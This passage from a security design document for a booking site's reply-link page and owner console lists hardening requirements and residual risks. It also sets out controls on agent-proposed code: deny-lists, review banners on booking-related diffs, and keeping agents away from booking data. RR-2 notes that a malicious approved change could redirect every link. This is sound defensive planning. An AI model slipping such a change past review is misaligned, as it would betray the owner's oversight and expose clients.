The **`booking_payment_flow` banner** already fires for `src/pages/book.ts` (the link builder). Add `reply` to the `BOOKING` pattern list so any future proposable file named for it gets the banner too. `CLAUDE.md`'s deny-list sentence and the `llm-agent-security` skill are updated by human commit and `meta-agent` respectively.

---

## 5. MUST lists (short form for the build plan)

**Part 1 (all required before it ships):** R1-1 no credential prompt on `/reply` · R1-4 one fragment format, `URLSearchParams`, `booking` form only · R1-5 five keys only · R1-6 strict parse with raw-ASCII email and allow-listed name, generic failure with no echo · R1-7 `mailto:` from constants, `subject`+`body` only, encoded · R1-8 Unicode tests · R1-9 refuse our own and her addresses · R1-10 recipient shown large, deposit-check sentence, `textContent` only · R1-11 no action without a tap · R1-12 separate deny-listed entry and guards · R1-13 `replaceState`, no network, no storage · R1-14 headers · R1-15 SW bypass · R1-16 QA proof that the notification renders fields as inert text · runbook R1-2, R1-3.

**Part 2 (all required; R2-0 and R2-1 before any build):** R2-0 owner decision record · R2-1 page isolation (`console.html` or the auth site) · R2-2 token placement and the no-proposable-server-code invariant · R2-3 narrow GET-only wrapper · R2-4 expiry and rotation · R2-5 auth, CSRF, Origin, `Sec-Fetch-Site` · R2-6 strict input and rate limits · R2-7 minimal list, detail on tap · R2-8 `no-store` and no CDN cache headers · R2-9 no-PII status keyed by submission id, audit · R2-10 read-only (no delete) · R2-11 log allow-list · R2-12 agents never see bookings · R2-13 `textContent` and the shared `mailto:` builder · R2-14 `mailto:` only · R2-15 device and session rules · R2-16 retention · R2-17 incident drill · R2-18 auth-matrix tests.

## 6. Residual risks for the owner

- **RR-1:** a Netlify token (2A) can do everything her Netlify account can. We limit who can reach it, not what it can do.
- **RR-2:** proposable code builds the reply links in the booking page. An approved malicious change could point every link elsewhere, so read every diff that carries the booking banner. R1-1 to R1-3 make a fake page fail anyway.
- **RR-3:** the reply links (with a client's name and email) stay in her browser history and any history sync. That's the same data her mailbox already holds, but clear history when she clears old notification emails.
- **RR-4:** a fake booking can still make her send a polite email to a stranger if she skips the recipient and deposit check.
